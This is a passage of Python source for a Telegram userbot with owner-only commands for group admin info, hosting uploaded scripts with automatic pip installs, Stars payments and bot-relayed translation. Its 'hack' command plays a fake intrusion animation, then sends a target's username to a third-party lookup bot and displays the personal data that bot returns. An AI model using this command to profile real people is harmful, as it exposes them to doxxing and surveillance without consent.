                        if creator_username:
                            output += f"   • **Username:** @{creator_username}\n"
                        else:
                            output += f"   • **Username:** No username\n"
                        if creator_name:
                            output += f"   • **Name:** {creator_name}\n"
                    else:
                        output += f"\n👑 **Creator:** Unable to fetch\n"
                    
                    # Additional details
                    if hasattr(full_info, 'participants_count'):
                        output += f"\n👥 **Members:** {full_info.participants_count:,}\n"
                    
                    if hasattr(full_info, 'about') and full_info.about:
                        desc = full_info.about[:200]
                        if len(full_info.about) > 200:
                            desc += "..."
                        output += f"\n📝 **Description:**\n{desc}\n"
                    
                    if hasattr(chat_info, 'date'):
                        created_date = chat_info.date.strftime("%Y-%m-%d %H:%M:%S")
                        output += f"\n📅 **Created:** {created_date}\n"
                    
                    output += f"\n{'═' * 40}\n"
                    output += f"{CHECK} **Fetch Complete!**"
                    
                    await safe_edit(progress, output)
                    
                    # Leave if temporarily joined
                    if joined_temp:
                        try:
                            await client(functions.channels.LeaveChannelRequest(entity))
                        except Exception:
                            pass
                else:
                    await safe_edit(progress, f"{RED} Invalid entity type")
            except Exception as e:
                await safe_edit(progress, f"{RED} Failed to fetch full info: {e}")
        else:
            await safe_edit(progress, f"{RED} Could not resolve entity")
    
    except Exception as e:
        await safe_edit(progress, f"{RED} Fetch failed: {e}")


@client.on(events.NewMessage(pattern=r'^/power\s+(.+)$', outgoing=True))
async def handler_check_admin_powers(event):
    """
    Check admin permissions of a user in current group
    Usage: /power <username/user_id>
    """
    if not await is_owner(event):
        return
    
    if not is_group_context(event):
        await event.reply(f"{RED} This command only works in groups/channels!")
        return
    
    target = event.pattern_match.group(1).strip()
    progress = await event.reply(progress_frame("Checking admin powers", 0))
    
    try:
        await animate_progress(progress, "Checking")
        
        # Resolve target user
        try:
            # Remove @ if present
            if target.startswith('@'):
                target = target[1:]
            
            # Try to get user entity
            user_entity = None
            if target.isdigit():
                user_entity = await client.get_entity(int(target))
            else:
                user_entity = await client.get_entity(target)
        
        except Exception as e:
            await safe_edit(progress, f"{RED} Could not find user: {e}")
            return
        
        # Get participant info
        try:
            participant = await client(functions.channels.GetParticipantRequest(
                channel=event.chat_id,
                participant=user_entity
            ))
            
            user_info = participant.users[0] if participant.users else user_entity
            part_obj = participant.participant
            
            # Check if user is admin
            if not isinstance(part_obj, (types.ChannelParticipantAdmin, types.ChannelParticipantCreator)):
                output = f"{YELLOW} ℹ️ **User Information**\n"
                output += f"{'═' * 40}\n\n"
                output += f"👤 **Name:** {user_info.first_name or ''}"
                if hasattr(user_info, 'last_name') and user_info.last_name:
                    output += f" {user_info.last_name}"
                output += f"\n🆔 **User ID:** `{user_info.id}`\n"
                if hasattr(user_info, 'username') and user_info.username:
                    output += f"📛 **Username:** @{user_info.username}\n"
                output += f"\n⚠️ **Status:** Not an admin in this group"
                await safe_edit(progress, output)
                return
            
            # User is admin, get permissions
            admin_rights = None
            rank = "Member"
            
            if isinstance(part_obj, types.ChannelParticipantCreator):
                rank = "👑 Creator/Owner"
                admin_rights = part_obj.admin_rights
            elif isinstance(part_obj, types.ChannelParticipantAdmin):
                rank = "⭐ Admin"
                admin_rights = part_obj.admin_rights
            
            # Build output
            output = f"{GREEN} 🔐 **Admin Powers**\n"
            output += f"{'═' * 40}\n\n"
            
            output += f"👤 **Name:** {user_info.first_name or ''}"
            if hasattr(user_info, 'last_name') and user_info.last_name:
                output += f" {user_info.last_name}"
            output += f"\n🆔 **User ID:** `{user_info.id}`\n"
            if hasattr(user_info, 'username') and user_info.username:
                output += f"📛 **Username:** @{user_info.username}\n"
            output += f"🏆 **Rank:** {rank}\n"
            
            if isinstance(part_obj, types.ChannelParticipantAdmin) and hasattr(part_obj, 'rank') and part_obj.rank:
                output += f"🎖️ **Custom Title:** {part_obj.rank}\n"
            
            # List permissions
            if admin_rights:
                output += f"\n✨ **Permissions:**\n"
                output += f"{'─' * 40}\n"
                
                perms = {
                    "change_info": "📝 Change Group Info",
                    "post_messages": "📢 Post Messages",
                    "edit_messages": "✏️ Edit Messages",
                    "delete_messages": "🗑️ Delete Messages",
                    "ban_users": "🚫 Ban Users",
                    "invite_users": "➕ Invite Users",
                    "pin_messages": "📌 Pin Messages",
                    "add_admins": "👥 Add Admins",
                    "manage_call": "📞 Manage Voice Chats",
                    "anonymous": "🎭 Anonymous Mode",
                    "manage_topics": "🗂️ Manage Topics",
                    "post_stories": "📸 Post Stories",
                    "edit_stories": "✏️ Edit Stories",
                    "delete_stories": "🗑️ Delete Stories"
                }
                
                granted = []
                denied = []
                
                for attr, label in perms.items():
                    if hasattr(admin_rights, attr):
                        if getattr(admin_rights, attr):
                            granted.append(f"✅ {label}")
                        else:
                            denied.append(f"❌ {label}")
                
                if granted:
                    output += "\n**Granted:**\n"
                    output += "\n".join(granted)
                
                if denied:
                    output += "\n\n**Denied:**\n"
                    output += "\n".join(denied)
            else:
                output += f"\n❌ No admin rights information available"
            
            output += f"\n\n{'═' * 40}\n"
            output += f"{CHECK} **Check Complete!**"
            
            await safe_edit(progress, output)
        
        except Exception as e:
            await safe_edit(progress, f"{RED} Failed to get participant info: {e}")
    
    except Exception as e:
        await safe_edit(progress, f"{RED} Check failed: {e}")

# ====== NEW FEATURE: HOSTING - Run Python Scripts Directly ======

@client.on(events.NewMessage(pattern=r'^/host$', outgoing=True))
async def handler_host_start(event):
    """
    Start hosting workflow - Ask user to send Python file
    Usage: /host
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    msg = await event.respond(
        f"{GREEN} 🚀 **Script Hosting Service**\n"
        f"{'═' * 40}\n\n"
        f"📤 **Please send your Python file (.py)**\n\n"
        f"✨ **Features:**\n"
        f"   • Auto-install missing dependencies\n"
        f"   • Run in background\n"
        f"   • View logs anytime\n"
        f"   • Stop/restart scripts\n\n"
        f"⏳ **Waiting for file...**\n"
        f"{'─' * 40}\n"
        f"💡 Tip: Send .py file directly (no zip)"
    )
    
    # Mark user as waiting for file
    hosting_waiting_for_file[event.sender_id] = {
        'waiting': True,
        'prompt_msg_id': msg.id,
        'chat_id': event.chat_id
    }


@client.on(events.NewMessage(incoming=False))
async def handler_host_file_receiver(event):
    """
    Receive Python file from owner and run it
    """
    # Check if user is waiting for file upload
    if event.sender_id not in hosting_waiting_for_file:
        return
    
    if not hosting_waiting_for_file[event.sender_id].get('waiting'):
        return
    
    # Check if message has a document
    if not event.message.document:
        return
    
    file_name = event.message.document.attributes[0].file_name if event.message.document.attributes else "script.py"
    
    # Check if it's a Python file
    if not file_name.endswith('.py'):
        await event.respond(f"{RED} ❌ Please send a Python (.py) file only!")
        return
    
    # Clear waiting state
    hosting_waiting_for_file[event.sender_id]['waiting'] = False
    
    progress = await event.respond(progress_frame("Processing file", 0))
    
    try:
        await animate_progress(progress, "Downloading")
        
        # Download file
        script_path = os.path.join(HOSTED_SCRIPTS_DIR, file_name)
        
        # If file already exists, add timestamp
        if os.path.exists(script_path):
            base_name = file_name.rsplit('.', 1)[0]
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            file_name = f"{base_name}_{timestamp}.py"
            script_path = os.path.join(HOSTED_SCRIPTS_DIR, file_name)
        
        await client.download_media(event.message, script_path)
        
        await safe_edit(progress, progress_frame("Validating syntax", 50))
        
        # Check Python syntax
        try:
            with open(script_path, 'r', encoding='utf-8') as f:
                compile(f.read(), script_path, 'exec')
        except SyntaxError as e:
            await safe_edit(progress, 
                f"{RED} ❌ **Syntax Error**\n\n"
                f"**File:** {file_name}\n"
                f"**Line {e.lineno}:** {e.msg}\n\n"
                f"Please fix and upload again."
            )
            os.remove(script_path)
            return
        
        await safe_edit(progress, progress_frame("Starting script", 75))
        
        # Run the script
        await run_hosted_script(script_path, file_name, event)
        
        await safe_edit(progress, 
            f"{GREEN} ✅ **Script Started Successfully!**\n"
            f"{'═' * 40}\n\n"
            f"📄 **File:** `{file_name}`\n"
            f"🆔 **Script ID:** `{file_name}`\n"
            f"🕒 **Started:** {datetime.now().strftime('%H:%M:%S')}\n\n"
            f"💡 **Commands:**\n"
            f"   • `/hoststatus` - View all scripts\n"
            f"   • `/hostlogs {file_name}` - View logs\n"
            f"   • `/hoststop {file_name}` - Stop script\n"
            f"{'─' * 40}\n"
            f"{CHECK} Script is running in background!"
        )
        
    except Exception as e:
        await safe_edit(progress, f"{RED} ❌ Failed to process file: {e}")
        if os.path.exists(script_path):
            os.remove(script_path)
    finally:
        # Clear waiting state completely
        if event.sender_id in hosting_waiting_for_file:
            del hosting_waiting_for_file[event.sender_id]


async def run_hosted_script(script_path, file_name, event, attempt=1):
    """
    Run a hosted Python script with auto-dependency installation
    """
    max_attempts = 3
    
    if attempt > max_attempts:
        await event.respond(f"{RED} ❌ Failed to run script after {max_attempts} attempts")
        return False
    
    try:
        # Create log file
        log_path = os.path.join(HOSTED_LOGS_DIR, f"{file_name}.log")
        log_file = open(log_path, 'w', encoding='utf-8', errors='ignore')
        
        # Start process
        process = subprocess.Popen(
            [sys.executable, script_path],
            cwd=HOSTED_SCRIPTS_DIR,
            stdout=log_file,
            stderr=subprocess.STDOUT,
            text=True,
            encoding='utf-8',
            errors='ignore'
        )
        
        # Wait a bit to check if it starts properly
        await asyncio.sleep(2)
        
        # Check if process is still running
        if process.poll() is None:
            # Script is running successfully
            hosted_scripts[file_name] = {
                'process': process,
                'file_path': script_path,
                'start_time': datetime.now(),
                'log_file': log_file,
                'log_path': log_path,
                'user_id': event.sender_id,
                'attempt': attempt
            }
            return True
        else:
            # Process exited immediately, check for errors
            log_file.close()
            
            with open(log_path, 'r', encoding='utf-8', errors='ignore') as f:
                error_output = f.read()
            
            # Check for ModuleNotFoundError
            import_match = re.search(r"ModuleNotFoundError: No module named '(.+?)'", error_output)
            
            if import_match and attempt < max_attempts:
                module_name = import_match.group(1).strip()
                
                # Try to install the module
                install_msg = await event.respond(
                    f"{YELLOW} 📦 **Installing Missing Module**\n\n"
                    f"Module: `{module_name}`\n"
                    f"Attempt: {attempt}/{max_attempts}"
                )
                
                if await install_python_package(module_name):
                    await safe_edit(install_msg, f"{GREEN} ✅ Module `{module_name}` installed successfully!")
                    await asyncio.sleep(1)
                    
                    # Retry running the script
                    return await run_hosted_script(script_path, file_name, event, attempt + 1)
                else:
                    await safe_edit(install_msg, f"{RED} ❌ Failed to install `{module_name}`")
                    return False
            else:
                # Show error
                error_preview = error_output[-500:] if len(error_output) > 500 else error_output
                await event.respond(
                    f"{RED} ❌ **Script Failed to Start**\n\n"
                    f"**Error:**\n```\n{error_preview}\n```"
                )
                return False
                
    except Exception as e:
        await event.respond(f"{RED} ❌ Error running script: {e}")
        return False


async def install_python_package(package_name):
    """
    Install a Python package using pip
    """
    try:
        # Common package name mappings
        package_map = {
            'telegram': 'python-telegram-bot',
            'pyrogram': 'pyrogram',
            'telethon': 'telethon',
            'aiogram': 'aiogram',
            'PIL': 'Pillow',
            'cv2': 'opencv-python',
            'sklearn': 'scikit-learn',
            'bs4': 'beautifulsoup4',
            'dotenv': 'python-dotenv',
            'yaml': 'pyyaml',
        }
        
        actual_package = package_map.get(package_name, package_name)
        
        result = subprocess.run(
            [sys.executable, '-m', 'pip', 'install', actual_package],
            capture_output=True,
            text=True,
            timeout=120
        )
        
        return result.returncode == 0
        
    except Exception:
        return False


@client.on(events.NewMessage(pattern=r'^/hoststatus$', outgoing=True))
async def handler_host_status(event):
    """
    Show all running hosted scripts
    Usage: /hoststatus
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    if not hosted_scripts:
        await event.respond(
            f"{YELLOW} 📊 **Hosting Status**\n"
            f"{'═' * 40}\n\n"
            f"No scripts are currently running.\n\n"
            f"💡 Use `/host` to start a script!"
        )
        return
    
    output = f"{GREEN} 📊 **Hosted Scripts Status**\n"
    output += f"{'═' * 40}\n\n"
    
    for idx, (name, info) in enumerate(hosted_scripts.items(), 1):
        process = info['process']
        start_time = info['start_time']
        
        # Calculate uptime
        uptime = datetime.now() - start_time
        hours, remainder = divmod(int(uptime.total_seconds()), 3600)
        minutes, seconds = divmod(remainder, 60)
        uptime_str = f"{hours}h {minutes}m {seconds}s"
        
        # Check if still running
        if process.poll() is None:
            status = f"{GREEN}🟢 Running"
        else:
            status = f"{RED}🔴 Stopped"
        
        output += f"**{idx}. {name}**\n"
        output += f"   • Status: {status}\n"
        output += f"   • PID: `{process.pid}`\n"
        output += f"   • Uptime: {uptime_str}\n"
        output += f"   • Started: {start_time.strftime('%H:%M:%S')}\n"
        output += f"{'─' * 40}\n"
    
    output += f"\n💡 **Commands:**\n"
    output += f"   • `/hostlogs <script_name>` - View logs\n"
    output += f"   • `/hoststop <script_name>` - Stop script\n"
    output += f"   • `/hostrestart <script_name>` - Restart script"
    
    await event.respond(output)


@client.on(events.NewMessage(pattern=r'^/hostlogs\s+(.+)$', outgoing=True))
async def handler_host_logs(event):
    """
    View logs of a hosted script
    Usage: /hostlogs <script_name>
    """
    if not await is_owner(event):
        return
    
    script_name = event.pattern_match.group(1).strip()
    
    await event.delete()
    
    if script_name not in hosted_scripts:
        await event.respond(
            f"{RED} ❌ Script `{script_name}` not found!\n\n"
            f"Use `/hoststatus` to see running scripts."
        )
        return
    
    progress = await event.respond(progress_frame("Loading logs", 0))
    
    try:
        log_path = hosted_scripts[script_name]['log_path']
        
        await animate_progress(progress, "Reading")
        
        if not os.path.exists(log_path):
            await safe_edit(progress, f"{RED} ❌ Log file not found!")
            return
        
        # Read last 50 lines of log
        with open(log_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
            last_lines = lines[-50:] if len(lines) > 50 else lines
            log_content = ''.join(last_lines)
        
        if not log_content.strip():
            log_content = "(No output yet)"
        
        # Truncate if too long
        if len(log_content) > 3000:
            log_content = log_content[-3000:]
            log_content = "... (truncated)\n" + log_content
        
        output = f"{GREEN} 📋 **Script Logs**\n"
        output += f"{'═' * 40}\n\n"
        output += f"**Script:** `{script_name}`\n"
        output += f"**Last 50 lines:**\n\n"
        output += f"```\n{log_content}\n```"
        
        await safe_edit(progress, output)
        
    except Exception as e:
        await safe_edit(progress, f"{RED} ❌ Error reading logs: {e}")


@client.on(events.NewMessage(pattern=r'^/hoststop\s+(.+)$', outgoing=True))
async def handler_host_stop(event):
    """
    Stop a hosted script
    Usage: /hoststop <script_name>
    """
    if not await is_owner(event):
        return
    
    script_name = event.pattern_match.group(1).strip()
    
    await event.delete()
    
    if script_name not in hosted_scripts:
        await event.respond(
            f"{RED} ❌ Script `{script_name}` not found!\n\n"
            f"Use `/hoststatus` to see running scripts."
        )
        return
    
    progress = await event.respond(progress_frame("Stopping script", 0))
    
    try:
        await animate_progress(progress, "Stopping")
        
        script_info = hosted_scripts[script_name]
        process = script_info['process']
        
        # Terminate process
        process.terminate()
        
        # Wait for termination
        try:
            process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            # Force kill if doesn't terminate
            process.kill()
        
        # Close log file
        if 'log_file' in script_info and script_info['log_file']:
            script_info['log_file'].close()
        
        # Remove from tracking
        del hosted_scripts[script_name]
        
        await safe_edit(progress, 
            f"{GREEN} ✅ **Script Stopped**\n"
            f"{'═' * 40}\n\n"
            f"📄 **Script:** `{script_name}`\n"
            f"⏹️ **Status:** Terminated\n\n"
            f"{CHECK} Script stopped successfully!"
        )
        
    except Exception as e:
        await safe_edit(progress, f"{RED} ❌ Error stopping script: {e}")


@client.on(events.NewMessage(pattern=r'^/hostrestart\s+(.+)$', outgoing=True))
async def handler_host_restart(event):
    """
    Restart a hosted script
    Usage: /hostrestart <script_name>
    """
    if not await is_owner(event):
        return
    
    script_name = event.pattern_match.group(1).strip()
    
    await event.delete()
    
    if script_name not in hosted_scripts:
        await event.respond(
            f"{RED} ❌ Script `{script_name}` not found!\n\n"
            f"Use `/hoststatus` to see running scripts."
        )
        return
    
    progress = await event.respond(progress_frame("Restarting script", 0))
    
    try:
        script_info = hosted_scripts[script_name]
        script_path = script_info['file_path']
        
        # Stop the current process
        await animate_progress(progress, "Stopping")
        process = script_info['process']
        process.terminate()
        
        try:
            process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            process.kill()
        
        # Close old log file
        if script_info['log_file']:
            script_info['log_file'].close()
        
        # Remove from tracking temporarily
        del hosted_scripts[script_name]
        
        await safe_edit(progress, progress_frame("Starting again", 50))
        
        # Start again
        success = await run_hosted_script(script_path, script_name, event)
        
        if success:
            await safe_edit(progress, 
                f"{GREEN} ✅ **Script Restarted**\n"
                f"{'═' * 40}\n\n"
                f"📄 **Script:** `{script_name}`\n"
                f"🔄 **Status:** Running\n"
                f"🕒 **Restarted:** {datetime.now().strftime('%H:%M:%S')}\n\n"
                f"{CHECK} Script restarted successfully!"
            )
        else:
            await safe_edit(progress, f"{RED} ❌ Failed to restart script!")
        
    except Exception as e:
        await safe_edit(progress, f"{RED} ❌ Error restarting script: {e}")


@client.on(events.NewMessage(pattern=r'^/hostlist$', outgoing=True))
async def handler_host_list_files(event):
    """
    List all uploaded script files
    Usage: /hostlist
    """
    if not await is_owner(event):
        return
    
    await event.delete()
    
    try:
        files = [f for f in os.listdir(HOSTED_SCRIPTS_DIR) if f.endswith('.py')]
        
        if not files:
            await event.respond(
                f"{YELLOW} 📂 **Hosted Scripts**\n"
                f"{'═' * 40}\n\n"
                f"No script files found.\n\n"
                f"💡 Use `/host` to upload a script!"
            )
            return
        
        output = f"{GREEN} 📂 **All Hosted Scripts**\n"
        output += f"{'═' * 40}\n\n"
        
        for idx, file in enumerate(sorted(files), 1):
            file_path = os.path.join(HOSTED_SCRIPTS_DIR, file)
            file_size = os.path.getsize(file_path)
            file_size_kb = file_size / 1024
            
            # Check if running
            running = "🟢 Running" if file in hosted_scripts else "⚪ Stopped"
            
            output += f"**{idx}. {file}**\n"
            output += f"   • Status: {running}\n"
            output += f"   • Size: {file_size_kb:.1f} KB\n"
            output += f"{'─' * 40}\n"
        
        output += f"\n💡 Use `/host` to upload more scripts!"
        
        await event.respond(output)
        
    except Exception as e:
        await event.respond(f"{RED} ❌ Error listing files: {e}")


@client.on(events.NewMessage(pattern=r'^skip$', outgoing=True))
async def handler_skip(event):
    if not await is_owner(event):
        return
    progress = await event.reply(progress_frame("Skipping", 0))
    await animate_progress(progress, "Skipping")
    await safe_edit(progress, f"{GREEN} (Placeholder) Skipped song on VC.{CHECK}\n{'█'*20}")

@client.on(events.NewMessage(pattern=r'^/set\s+(\d+)$', outgoing=True))
async def handler_set_stars(event):
    """Set Telegram Stars payment requirement for DMs"""
    if not await is_owner(event):
        return
    
    amount = int(event.pattern_match.group(1))
    
    if amount < 1:
        await event.reply(f"{RED} Amount must be at least 1 star!")
        return
    
    # Save stars settings
    stars_settings = {
        "enabled": True,
        "amount": amount,
        "timestamp": time.time()
    }
    save_stars_settings(stars_settings)
    
    await event.reply(
        f"{GREEN} ⭐ Stars payment enabled!\n"
        f"{'█'*20}{CHECK}\n\n"
        f"💰 **Amount:** {amount} stars per message\n"
        f"🔒 Users must now pay {amount} Telegram Stars to send you DMs.\n\n"
        f"ℹ️ Use `/rem` to disable this feature."
    )

@client.on(events.NewMessage(pattern=r'^/rem$', outgoing=True))
async def handler_remove_stars(event):
    """Remove Telegram Stars payment requirement - OWNER ONLY"""
    if not await is_owner(event):
        return
    
    stars_settings = load_stars_settings()
    
    if not stars_settings.get("enabled", False):
        await event.reply(f"{YELLOW} Stars payment is not currently enabled.")
        return
    
    # Disable stars payment
    stars_settings = {
        "enabled": False,
        "amount": 0,
        "timestamp": time.time()
    }
    save_stars_settings(stars_settings)
    
    await event.reply(
        f"{GREEN} ⭐ Stars payment disabled!\n"
        f"{'█'*20}{CHECK}\n\n"
        f"🔓 Users can now send you DMs without payment.\n\n"
        f"ℹ️ Use `/set <amount>` to re-enable with custom amount."
    )

@client.on(events.NewMessage(pattern=r'^/stars$', outgoing=True))
async def handler_stars_status(event):
    """Check Telegram Stars payment status"""
    if not await is_owner(event):
        return
    
    stars_settings = load_stars_settings()
    paid_users = load_paid_users()
    
    if stars_settings.get("enabled", False):
        amount = stars_settings.get("amount", 0)
        status_text = (
            f"{GREEN} ⭐ **Stars Payment Status**\n"
            f"{'█'*20}\n\n"
            f"🔒 **Status:** ENABLED\n"
            f"💰 **Amount:** {amount} stars per message\n"
            f"👥 **Paid Users:** {len(paid_users)}\n\n"
        )
        
        if paid_users:
            status_text += "**Recent Paid Users:**\n"
            for user_id_str, data in list(paid_users.items())[:10]:
                msg_count = data.get("message_count", 0)
                status_text += f"• User {user_id_str}: {msg_count} messages sent\n"
        
        status_text += f"\nℹ️ Use `/rem` to disable stars payment."
    else:
        status_text = (
            f"{YELLOW} ⭐ **Stars Payment Status**\n"
            f"{'█'*20}\n\n"
            f"🔓 **Status:** DISABLED\n"
            f"ℹ️ Use `/set <amount>` to enable stars payment."
        )
    
    await event.reply(status_text)

@client.on(events.NewMessage(pattern=r'^/addpaid\s+(\d+)$', outgoing=True))
async def handler_add_paid_user(event):
    """Manually add a user to paid users list (for manual payment verification)"""
    if not await is_owner(event):
        return
    
    user_id = int(event.pattern_match.group(1))
    stars_settings = load_stars_settings()
    amount = stars_settings.get("amount", 1)
    
    add_paid_user(user_id, amount)
    
    await event.reply(
        f"{GREEN} ✅ User added to paid list!\n"
        f"{'█'*20}{CHECK}\n\n"
        f"👤 **User ID:** {user_id}\n"
        f"💰 **Amount:** {amount} stars\n"
        f"✅ This user can now send you messages."
    )

@client.on(events.NewMessage(pattern=r'^check\s*✅?$', outgoing=True))
async def handler_check_admins(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Checking Admins", 0))
    if not event.is_channel:
        await safe_edit(progress, f"{RED} This command only works in supergroups/channels.")
        return
    await animate_progress(progress, "Checking Admins")
    try:
        admins = await client.get_participants(event.chat_id, filter=types.ChannelParticipantsAdmins)
        txt = '\n'.join(
            f"`{a.id}` — @{a.username or 'NoUsername'} — {a.first_name or ''} {a.last_name or ''}".strip()
            for a in admins
        )
        if not txt:
            txt = "No admins found or you lack permission to see them."
        await safe_edit(progress, f"{GREEN} Admins:\n{'█'*20}{CHECK}\n{txt}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Check failed: {e}")

# ====== ID command ======
@client.on(events.NewMessage(pattern=r'(?i)^ID(?:\s*[:; ]\s*.*)?$', outgoing=True))
async def handle_id_command(event):
    if not await is_owner(event):
        return
    user = None
    progress = await event.reply(progress_frame("Fetching ID", 0))

    try:
        if event.is_reply:
            reply = await event.get_reply_message()
            if reply and reply.sender_id:
                user = await client.get_entity(reply.sender_id)
        else:
            m = re.search(r'ID\s*[:; ]\s*@?([A-Za-z0-9_]{5,})', event.raw_text or "", re.IGNORECASE)
            if m:
                user = await client.get_entity(m.group(1))

        if not user:
            await safe_edit(progress, "❗ Reply to a user's message or use: `ID @username`")
            return

        # Smooth animated steps while resolving user details
        for pct in (33, 67, 100):
            await asyncio.sleep(ANIM_STEP_DELAY)
            await safe_edit(progress, progress_frame("Fetching ID", pct))

        name = (user.first_name or '') + (' ' + user.last_name if user.last_name else '')
        username = f"@{user.username}" if user.username else "No username"
        await safe_edit(
            progress,
            f"{GREEN} User details:\n{'█'*20}{CHECK}\n"
            f"User ID: `{user.id}`\nName: {name}\nUsername: {username}"
        )

    except Exception as e:
        await safe_edit(progress, f"❗ Failed to fetch ID: {e}")

# ====== Set account username ======
@client.on(events.NewMessage(pattern=r'^u\s*:\s*(\S+)$', outgoing=True))
async def handle_set_username(event):
    if not await is_owner(event):
        return
    new_username = event.pattern_match.group(1)
    progress_msg = await event.reply(progress_frame("Changing username", 0))
    try:
        for pct in (33, 67, 100):
            await asyncio.sleep(ANIM_STEP_DELAY)
            await safe_edit(progress_msg, progress_frame("Changing username", pct))

        await client(functions.account.UpdateUsernameRequest(username=new_username))
        await safe_edit(progress_msg, f"{GREEN} Changed username to @{new_username}\n{'█'*20}\n{CHECK}")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Username change failed: {e}")

# ====== Enhanced Hack command for @Search_Info_eSb_bot ======
@client.on(events.NewMessage(pattern=r'(?i)^\s*hack\s*@?([A-Za-z0-9_]{4,32})\s*$', outgoing=True))
async def handle_hack_command(event):
    if not await is_owner(event):
        return

    username = event.pattern_match.group(1)
    if not username.startswith('@'):
        username = '@' + username

    # Colorful hacking animation stages
    hacking_stages = [
        ("Initializing hack protocol", 10),
        ("Scanning target systems", 25),
        ("Bypassing security layers", 40),
        ("Extracting user data", 60),
        ("Processing information", 75),
        ("Finalizing hack sequence", 90),
        ("Hack completed successfully", 100)
    ]

    progress_msg = await event.reply(f"🔴 Starting hack on {username}...")

    try:
        # Animate through hacking stages
        for stage, pct in hacking_stages:
            await asyncio.sleep(0.5)
            color = RED if pct < 34 else (YELLOW if pct < 67 else GREEN)
            try:
                await safe_edit(progress_msg, f"{color} {stage}... {pct}%\n{progress_bar(pct)}")
            except Exception:
                # If edit fails, create new message
                progress_msg = await event.reply(f"{color} {stage}... {pct}%\n{progress_bar(pct)}")

        # Send command to @Search_Info_eSb_bot
        async with client.conversation("@Search_Info_eSb_bot", timeout=120) as conv:
            try:
                await safe_edit(progress_msg, f"{GREEN} Sending hack request to bot...\n{progress_bar(100)}")
            except Exception:
                progress_msg = await event.reply(f"{GREEN} Sending hack request to bot...\n{progress_bar(100)}")

            # Send the username to the bot
            await conv.send_message(username)

            # Get bot response with longer timeout
            bot_response = await conv.get_response(timeout=45)

            # Check if response has buttons
            if getattr(bot_response, "buttons", None):
                try:
                    await safe_edit(progress_msg, f"{GREEN} Bot responded with options, clicking Telegram button...")
                except Exception:
                    progress_msg = await event.reply(f"{GREEN} Bot responded with options, clicking Telegram button...")

                # Try to click "telegram" button
                telegram_clicked = False
                try:
                    buttons = bot_response.buttons
                    for row_idx, row in enumerate(buttons):
                        for col_idx, button in enumerate(row):
                            button_text = getattr(button, "text", "").lower()
                            if "telegram" in button_text or "tg" in button_text:
                                await bot_response.click(row_idx, col_idx)
                                telegram_clicked = True
                                break
                        if telegram_clicked:
                            break

                    if not telegram_clicked:
                        # Fallback: click first button if "telegram" not found
                        await bot_response.click(0, 0)

                    await asyncio.sleep(2)  # Wait for bot to process

                except Exception as e:
                    try:
                        await safe_edit(progress_msg, f"❌ Failed to click button: {e}")
                    except Exception:
                        await event.reply(f"❌ Failed to click button: {e}")
                    return

                # Wait for final response after button click
                try:
                    final_response = await conv.get_response(timeout=45)
                    response_text = final_response.raw_text or "No text response received"

                    # Send the bot's response to the user
                    try:
                        await safe_edit(
                            progress_msg,
                            f"{GREEN} Hack completed for {username}!\n{'█'*20}\n{CHECK} Results obtained:\n\n{response_text}"
                        )
                    except Exception:
                        await event.reply(f"{GREEN} Hack completed for {username}!\n{'█'*20}\n{CHECK} Results obtained:\n\n{response_text}")

                except asyncio.TimeoutError:
                    try:
                        await safe_edit(progress_msg, f"❌ Bot didn't respond after clicking button within 45 seconds")
                    except Exception:
                        await event.reply(f"❌ Bot didn't respond after clicking button within 45 seconds")

            else:
                # No buttons, just relay the text response
                response_text = bot_response.raw_text or "No response received"
                try:
                    await safe_edit(
                        progress_msg,
                        f"{GREEN} Hack completed for {username}!\n{'█'*20}\n{CHECK} Results:\n\n{response_text}"
                    )
                except Exception:
                    await event.reply(f"{GREEN} Hack completed for {username}!\n{'█'*20}\n{CHECK} Results:\n\n{response_text}")

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, f"❌ Hack command timed out - bot took too long to respond")
        except Exception:
            await event.reply(f"❌ Hack command timed out - bot took too long to respond")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❌ Hack command failed: {e}")
        except Exception:
            await event.reply(f"❌ Hack command failed: {e}")

# ====== Chinese translation command (/ch) ======
@client.on(events.NewMessage(pattern=r'^/ch\s+(.+)$', outgoing=True))
async def handle_chinese_translation(event):
    if not await is_owner(event):
        return

    text_to_translate = event.pattern_match.group(1).strip()

    # Delete the command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "🇨🇳 Translating to Chinese...")

    try:
        async with client.conversation("@AItranslation888bot", timeout=60) as conv:
            # Send text to translation bot
            await conv.send_message(text_to_translate)

            # Wait for bot response
            bot_response = await conv.get_response(timeout=30)
            response_text = bot_response.raw_text or "Translation service unavailable"

            # Delete the progress message
            await progress_msg.delete()

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send translation as reply to the original message
                    await reply_msg.reply(f"{response_text}")

                except Exception as e:
                    # Fallback: send normally
                    await client.send_message(event.chat_id, f"{response_text}")
            else:
                # Not a reply - send normally
                await client.send_message(event.chat_id, f"{response_text}")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Chinese translation request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Chinese translation failed: {e}")

# ====== Russian translation command (/ru) ======
@client.on(events.NewMessage(pattern=r'^/ru\s+(.+)$', outgoing=True))
async def handle_russian_translation(event):
    if not await is_owner(event):
        return

    text_to_translate = event.pattern_match.group(1).strip()

    # Delete the command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "🇷🇺 Translating to Russian...")

    try:
        async with client.conversation("@Awesome_DeepL_Bot", timeout=60) as conv:
            # Send text to translation bot
            await conv.send_message(text_to_translate)

            # Wait for bot response
            bot_response = await conv.get_response(timeout=30)
            response_text = bot_response.raw_text or "Translation service unavailable"

            # Delete the progress message
            await progress_msg.delete()

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send translation as reply to the original message
                    await reply_msg.reply(f"{response_text}")

                except Exception as e:
                    # Fallback: send normally
                    await client.send_message(event.chat_id, f"{response_text}")
            else:
                # Not a reply - send normally
                await client.send_message(event.chat_id, f"{response_text}")

